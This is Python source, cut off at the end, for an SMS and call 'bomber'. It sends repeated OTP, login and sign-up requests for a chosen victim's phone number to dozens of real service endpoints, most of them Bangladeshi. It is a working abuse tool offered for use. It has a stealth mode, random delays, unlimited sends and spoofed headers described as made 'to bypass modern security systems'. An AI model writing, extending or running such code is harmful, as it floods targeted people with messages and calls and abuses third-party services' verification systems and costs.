import os
import json
import asyncio
import logging
from datetime import datetime
from .config import G, R, Y, B, P, C, W, EXTERNAL_APIS_FILE
from .utils import clear, banner, get_random_phone
from .storage import load_data, save_data, save_number, list_saved_numbers
from .api_client import AsyncBomber
from .error_handler import setup_global_exception_handler

async def settings_menu():
    while True:
        clear()
        banner()
        data = load_data()
        settings = data.get("settings", {})
        
        stealth_status = f"{G}ON{W}" if settings.get("stealth_mode") else f"{R}OFF{W}"
        external_only_status = f"{G}ON{W}" if settings.get("external_only") else f"{R}OFF{W}"
        
        print(f"{Y}--- Settings ---{W}")
        print(f"{C}[1] Stealth Mode: {stealth_status}")
        print(f"{C}[2] External API Only: {external_only_status} {Y}(Disable Internal APIs){W}")
        print(f"{C}[3] Clear Saved Numbers")
        print(f"{C}[4] Manage External APIs")
        print(f"{C}[B] Back to Main Menu")
        
        choice = input(f"\n{Y}[?] Select Option: {W}").lower()
        
        if choice == '1':
            settings["stealth_mode"] = not settings.get("stealth_mode")
        elif choice == '2':
            settings["external_only"] = not settings.get("external_only")
        elif choice == '3':
            confirm = input(f"{R}[!] Are you sure you want to clear all saved numbers? (y/n): {W}").lower()
            if confirm == 'y':
                data["saved_numbers"] = {}
                logging.info(f"{G}[✓] All numbers cleared!{W}")
                await asyncio.sleep(1)
        elif choice == '4':
            await manage_external_apis()
        elif choice == 'b':
            break
        
        data["settings"] = settings
        save_data(data)

async def manage_external_apis():
    file_path = "external_apis.json"
    while True:
        clear()
        banner()
        if os.path.exists(file_path):
            try:
                with open(file_path, "r") as f:
                    apis = json.load(f)
            except:
                apis = []
        else:
            apis = []
            
        print(f"{Y}--- External API Management ---{W}")
        if not apis:
            print(f"{R}[!] No external APIs configured.{W}")
        else:
            for i, api in enumerate(apis, 1):
                status = f"{G}[Connected]{W}" if api.get("enabled", True) else f"{R}[Disconnected]{W}"
                print(f"{C}[{i}] {api.get('name')} {status}")
                print(f"    {W}URL: {api.get('url')}")
                print(f"    {W}Method: {api.get('method')} | Mode: {api.get('mode')}")
                if api.get("payload"):
                    print(f"    {W}Payload: {json.dumps(api.get('payload'))}")
                print("-" * 40)
        
        print(f"{G}[A] Add New API")
        print(f"{R}[D] Delete API")
        print(f"{Y}[T] Toggle Connect/Disconnect")
        print(f"{B}[B] Back")
        
        choice = input(f"{Y}[?] Select Option: {W}").lower()
        
        if choice == 'a':
            name = input(f"{C}[?] API Name: {W}")
            url = input(f"{C}[?] API URL (use {{phone}} for target): {W}")
            method = input(f"{C}[?] Method (GET/POST, default POST): {W}").upper() or "POST"
            mode = input(f"{C}[?] Mode (sms/call, default sms): {W}").lower() or "sms"
            
            payload = {}
            if method == "POST":
                print(f"{Y}[*] Enter JSON payload (e.g. {{\"phone\": \"{{phone}}\"}}). Leave empty for none.{W}")
                p_input = input(f"{C}[?] Payload: {W}")
                if p_input:
                    try:
                        payload = json.loads(p_input)
                    except:
                        print(f"{R}[!] Invalid JSON. Using empty payload.{W}")
            
            apis.append({
                "name": name,
                "url": url,
                "method": method,
                "mode": mode,
                "payload": payload,
                "enabled": True
            })
            with open(file_path, "w") as f:
                json.dump(apis, f, indent=4)
            print(f"{G}[✓] API Added!{W}")
            await asyncio.sleep(1)
            
        elif choice == 'd':
            if not apis: continue
            idx = input(f"{R}[?] Enter API number to delete: {W}")
            try:
                idx = int(idx) - 1
                if 0 <= idx < len(apis):
                    del apis[idx]
                    with open(file_path, "w") as f:
                        json.dump(apis, f, indent=4)
                    print(f"{G}[✓] API Deleted!{W}")
                else:
                    print(f"{R}[!] Invalid number.{W}")
            except:
                pass
            await asyncio.sleep(1)
            
        elif choice == 't':
            if not apis: continue
            idx = input(f"{Y}[?] Enter API number to toggle: {W}")
            try:
                idx = int(idx) - 1
                if 0 <= idx < len(apis):
                    apis[idx]["enabled"] = not apis[idx].get("enabled", True)
                    with open(file_path, "w") as f:
                        json.dump(apis, f, indent=4)
                    status = "Connected" if apis[idx]["enabled"] else "Disconnected"
                    print(f"{G}[✓] API {status}!{W}")
                else:
                    print(f"{R}[!] Invalid number.{W}")
            except:
                pass
            await asyncio.sleep(1)
            
        elif choice == 'b':
            break






def smart_api(func):
    async def wrapper(self, *args, **kwargs):
        parts = func.__name__.split('___')
        if len(parts) > 1:
            api_id = parts[0].replace('api_', '').upper()
            api_name_part = parts[1].replace('_', ' ').title()
            display_name = f'{api_id} - {api_name_part}'
        else:
            display_name = func.__name__

        if self.smart.is_blocked(display_name):
            return False
            
        fmt = self.smart.get_format(display_name)
        original_target = self.target
        self.target = NumberFormatter.format(original_target, fmt)
        
        token = current_api_fmt.set(fmt)
        try:
            result = await func(self, *args, **kwargs)
            return result
        finally:
            self.target = original_target
            current_api_fmt.reset(token)
    return wrapper


class AsyncBomber:
    def __init__(self, target, limit, mode='sms', stop_event=None, concurrency=50):
        self.target = target
        self.limit = limit # 0 means infinite
        self.mode = mode
        self.sent = 0
        self.failed = 0
        self.running = True
        self.stop_event = stop_event if stop_event else asyncio.Event()
        self.log_file = f"bombing_log_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        self.session = None # aiohttp session will be created later
        self.api_cooldowns = {} # Tracks cooldown for each API
        self.backoff_time = 30 # Initial backoff time in seconds
        self.request_batch_duration = 120 # Time in seconds to send requests before resting (2 minutes)
        self.rest_duration = 10 # Time in seconds to rest after a batch
        self.semaphore = asyncio.Semaphore(concurrency) # Limit concurrent requests to 10
        self.smart = SmartAPIController()
        self.external_apis = self.load_external_apis()

        with open(self.log_file, "w") as f:
            f.write(f"Bombing Session Log - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Target: {self.target} | Mode: {self.mode.upper()}\n")
            f.write("-" * 60 + "\n")

    async def __aenter__(self):
        self.session = aiohttp.ClientSession()
        return self

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        await self.session.close()

    def load_external_apis(self):
        file_path = "external_apis.json"
        if os.path.exists(file_path):
            try:
                with open(file_path, "r") as f:
                    return json.load(f)
            except Exception as e:
                logging.error(f"Error loading external APIs: {e}")
        return []

    async def run_external_api(self, api_config):
        name = api_config.get("name", "Unknown External API")
        url = api_config.get("url", "").replace("{phone}", self.target)
        method = api_config.get("method", "POST").upper()
        payload_template = api_config.get("payload", {})
        extra_headers = api_config.get("headers", {})

        # Prepare payload by replacing {phone}
        payload = {}
        if isinstance(payload_template, dict):
            for k, v in payload_template.items():
                if isinstance(v, str):
                    payload[k] = v.replace("{phone}", self.target)
                else:
                    payload[k] = v
        
        try:
            headers = self.get_headers(url, extra=extra_headers)
            if method == "GET":
                async with self.session.get(url, headers=headers, timeout=10) as res:
                    res_text = await res.text()
                    success = res.status in [200, 201]
                    await self.log_event(f"[EXT] {name}", success, res.status, response_text=res_text)
                    return success
            else:
                async with self.session.post(url, json=payload, headers=headers, timeout=10) as res:
                    res_text = await res.text()
                    success = res.status in [200, 201]
                    await self.log_event(f"[EXT] {name}", success, res.status, response_text=res_text)
                    return success
        except Exception as e:
            await self.log_event(f"[EXT] {name}", False, "Error", response_text=str(e))
            return False

    def get_headers(self, url=None, extra=None):
        """Generates advanced, dynamic, and platform-specific headers to bypass modern security systems."""
        user_agent = generate_dynamic_ua()
        
        # Determine platform and browser for Sec-Ch-Ua
        platform = "Unknown"
        if "iPhone" in user_agent or "iPad" in user_agent: platform = "iOS"
        elif "Android" in user_agent: platform = "Android"
        elif "Windows NT" in user_agent: platform = "Windows"
        elif "Macintosh" in user_agent: platform = "macOS"
        elif "Linux" in user_agent: platform = "Linux"

        # Extract major version from UA for Sec-Ch-Ua
        chrome_match = re.search(r'Chrome/(\d+)', user_agent)
        chrome_v = chrome_match.group(1) if chrome_match else "132"

        # Generate advanced Client-Hints
        sec_ch_ua = f'"Not_A Brand";v="8", "Chromium";v="{chrome_v}", "Google Chrome";v="{chrome_v}"'
        sec_ch_ua_mobile = "?1" if platform in ["iOS", "Android"] else "?0"
        sec_ch_ua_platform = f'"{platform}"'

        headers = {
            "User-Agent": user_agent,
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": random.choice(["en-US,en;q=0.9", "en-GB,en;q=0.8", "en-US,en;q=0.9,bn;q=0.8", "bn-BD,bn;q=0.9,en-US;q=0.8,en;q=0.7"]),
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Content-Type": "application/json; charset=UTF-8",
            "Connection": "keep-alive",
            "Sec-Ch-Ua": sec_ch_ua,
            "Sec-Ch-Ua-Mobile": sec_ch_ua_mobile,
            "Sec-Ch-Ua-Platform": sec_ch_ua_platform,
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-site" if url and "facebook.com" not in url else "cross-site",
            "DNT": "1",
            "Upgrade-Insecure-Requests": "1",
            "Cache-Control": "no-cache",
            "Pragma": "no-cache",
            "X-Requested-With": "XMLHttpRequest"
        }
        
        if url:
            parsed = urlparse(url)
            headers["Host"] = parsed.netloc
            headers["Origin"] = f"{parsed.scheme}://{parsed.netloc}"
            headers["Referer"] = f"{parsed.scheme}://{parsed.netloc}/"

        if extra:
            headers.update(extra)
            
        return headers
    async def log_event(self, api_name, success, status_code=None, fmt=None, response_text=None):
        # Improved success detection: check for common failure keywords in response body
        if success and response_text:
            failure_keywords = ["failed", "error", "invalid", "limit", "wrong", "denied", "blocked", "unauthorized", "forbidden"]
            if any(kw in response_text.lower() for kw in failure_keywords):
                success = False
                status_code = f"FakeSuccess({status_code})"

        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        status = f"{G}SUCCESS{W}" if success else f"{R}FAILED{W}"
        
        # Enhanced log entry with more details
        log_entry = f"[{timestamp}] API: {api_name:20} | Status: {status:15} | Code: {status_code:10} | Format: {str(fmt):10}\n"
        if response_text and not success:
            log_entry += f"    Response: {response_text[:100]}...\n"

        with open(self.log_file, "a") as f:
            f.write(log_entry)

        if success:
            self.sent += 1
            if fmt is not None: self.smart.report_result(api_name, fmt, True, status_code)
            color = G
            icon = "✓"
        else:
            self.failed += 1
            if fmt is not None: self.smart.report_result(api_name, fmt, False, status_code)
            color = R
            icon = "✗"
            
        # Display to console with enhanced formatting
        print(f"{W}[{timestamp}] {color}[{icon}] {api_name:20} {W}| {color}{status:7} {W}| Code: {Y}{status_code}{W}")
            
        # Add to cooldown if failed
        if not success and status_code and status_code != "Error":
            self.api_cooldowns[api_name.lower()] = asyncio.get_event_loop().time() + 60


    async def bomb_task(self):
        """Main task that selects and runs APIs in a loop."""
        api_methods = [getattr(self, m) for m in dir(self) if m.startswith('api_')]
        if not api_methods:
            logging.error(f"{R}[!] No APIs found to run!{W}")
            return

        start_time = asyncio.get_event_loop().time()
        
        while self.running and (self.limit == 0 or self.sent < self.limit):
            if self.stop_event.is_set():
                break
                
            # Check for rest duration
            current_time = asyncio.get_event_loop().time()
            if current_time - start_time > self.request_batch_duration:
                logging.info(f"{Y}[*] Resting for {self.rest_duration} seconds...{W}")
                await asyncio.sleep(self.rest_duration)
                start_time = asyncio.get_event_loop().time()

            # Randomly select an API
            method = random.choice(api_methods)
            api_name = method.__name__
            
            # Check cooldown
            if api_name.lower() in self.api_cooldowns:
                if current_time < self.api_cooldowns[api_name.lower()]:
                    continue
                else:
                    del self.api_cooldowns[api_name.lower()]

            async with self.semaphore:
                try:
                    await method()
                except Exception as e:
                    logging.debug(f"Error running {api_name}: {e}")
            
            # Small delay between requests to be stealthy
            await asyncio.sleep(random.uniform(0.5, 2.0))
    # SMS APIs

    @smart_api
    async def api_api_new_1(self):
        target = self.target
        url = "https://www.shwapno.com/api/auth".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_1 - www.shwapno.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_1 - www.shwapno.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_2(self):
        target = self.target
        url = "https://api.chardike.com/api/chardike-login-need".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_2 - api.chardike.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_2 - api.chardike.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_3(self):
        target = self.target
        url = "https://api.medeasy.health/api/send-otp/{phone}/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_3 - api.medeasy.health", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_3 - api.medeasy.health", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_4(self):
        target = self.target
        url = "https://api.sumashtech.com/api/check-user-exists".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_4 - api.sumashtech.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_4 - api.sumashtech.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_5(self):
        target = self.target
        url = "https://apiv1.bdtickets.com/api/v1/auth/otp/send".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_5 - apiv1.bdtickets.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_5 - apiv1.bdtickets.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_6(self):
        target = self.target
        url = "https://bb-api.bohubrihi.com/public/activity/otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_6 - bb-api.bohubrihi.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_6 - bb-api.bohubrihi.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_7(self):
        target = self.target
        url = "https://billing.proiojon.com/api/v1/auth/sign-up".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_7 - billing.proiojon.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_7 - billing.proiojon.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_8(self):
        target = self.target
        url = "https://api.volthbd.com/api/v1/auth/registrations".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_8 - api.volthbd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_8 - api.volthbd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_9(self):
        target = self.target
        url = "https://doctorlivebd.com/api/patient/auth/otpsend".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_9 - doctorlivebd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_9 - doctorlivebd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_10(self):
        target = self.target
        url = "https://doctorlivebd.com/api/patient/auth/sendotp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_10 - doctorlivebd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_10 - doctorlivebd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_11(self):
        target = self.target
        url = "https://reseller.circle.com.bd/api/v2/auth/signup".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_11 - reseller.circle.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_11 - reseller.circle.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_12(self):
        target = self.target
        url = "https://backend.sailor.clothing/api/v2/auth/signup".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_12 - backend.sailor.clothing", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_12 - backend.sailor.clothing", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_13(self):
        target = self.target
        url = "https://coreapi.shadhinmusic.com/api/v5/otp/otpreq".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_13 - coreapi.shadhinmusic.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_13 - coreapi.shadhinmusic.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_14(self):
        target = self.target
        url = "https://ultimateasiteapi.com/api/register-customer".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_14 - ultimateasiteapi.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_14 - ultimateasiteapi.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_15(self):
        target = self.target
        url = "https://webapi.robi.com.bd/v1/account/register/otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_15 - webapi.robi.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_15 - webapi.robi.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_16(self):
        target = self.target
        url = "https://www.8mbets.net/api/user/new-mobile-request".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_16 - www.8mbets.net", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_16 - www.8mbets.net", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_17(self):
        target = self.target
        url = "https://www.8mbets.net/api/user/request-forget-tac".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_17 - www.8mbets.net", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_17 - www.8mbets.net", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_18(self):
        target = self.target
        url = "https://www.aarong.com/api/auth/generate-token-web".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_18 - www.aarong.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_18 - www.aarong.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_19(self):
        target = self.target
        url = "https://www.salextra.com.bd/register?returnUrl=%2F".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_19 - www.salextra.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_19 - www.salextra.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_20(self):
        target = self.target
        url = "https://admin.beautybooth.com.bd/api/v2/auth/signup".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_20 - admin.beautybooth.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_20 - admin.beautybooth.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_21(self):
        target = self.target
        url = "https://chokrojan.com/api/v1/passenger/login/mobile".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_21 - chokrojan.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_21 - chokrojan.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_22(self):
        target = self.target
        url = "http://apibeta.iqra-live.com/api/v1/sent-otp/{phone}".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_22 - apibeta.iqra-live.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_22 - apibeta.iqra-live.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_23(self):
        target = self.target
        url = "https://backend.timezonebd.com/api/v1/user/otp-login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_23 - backend.timezonebd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_23 - backend.timezonebd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_24(self):
        target = self.target
        url = "https://developer.quizgiri.xyz:443/api/v2.0/send-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_24 - developer.quizgiri.xyz:443", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_24 - developer.quizgiri.xyz:443", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_25(self):
        target = self.target
        url = "https://weblogin.grameenphone.com/backend/api/v1/otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_25 - weblogin.grameenphone.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_25 - weblogin.grameenphone.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_26(self):
        target = self.target
        url = "https://www.jayabaji3.com/api/user/request-login-tac".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_26 - www.jayabaji3.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_26 - www.jayabaji3.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_27(self):
        target = self.target
        url = "https://cms.surveylancer.com/api/app/v1/user/otp-send".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_27 - cms.surveylancer.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_27 - cms.surveylancer.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_28(self):
        target = self.target
        url = "https://dressup.com.bd/?login=true&redirect_to&page=1".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_28 - dressup.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_28 - dressup.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_29(self):
        target = self.target
        url = "https://frontendapi.kireibd.com/api/v2/send-login-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_29 - frontendapi.kireibd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_29 - frontendapi.kireibd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_30(self):
        target = self.target
        url = "https://prod.saralifestyle.com/api/Master/SendTokenV1".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_30 - prod.saralifestyle.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_30 - prod.saralifestyle.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_31(self):
        target = self.target
        url = "https://www.jayabaji3.com/api/user/new-mobile-request".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_31 - www.jayabaji3.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_31 - www.jayabaji3.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_32(self):
        target = self.target
        url = "https://www.pkluck2.com/wps/verification/sms/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_32 - www.pkluck2.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_32 - www.pkluck2.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_33(self):
        target = self.target
        url = "https://w8team.top/api/sipcal/call1.php?number={phone}".replace("{phone}", target)
        try:
            async with self.session.get(url, json={"number": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_33 - w8team.top", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_33 - w8team.top", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_34(self):
        target = self.target
        url = "https://webloginda.grameenphone.com/backend/api/v1/otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_34 - webloginda.grameenphone.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_34 - webloginda.grameenphone.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_35(self):
        target = self.target
        url = "https://api.motionview.com.bd/api/send-otp-phone-signup".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_35 - api.motionview.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_35 - api.motionview.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_36(self):
        target = self.target
        url = "https://bikroy.com/en?login-modal=true&redirect-url=/en".replace("{phone}", target)
        try:
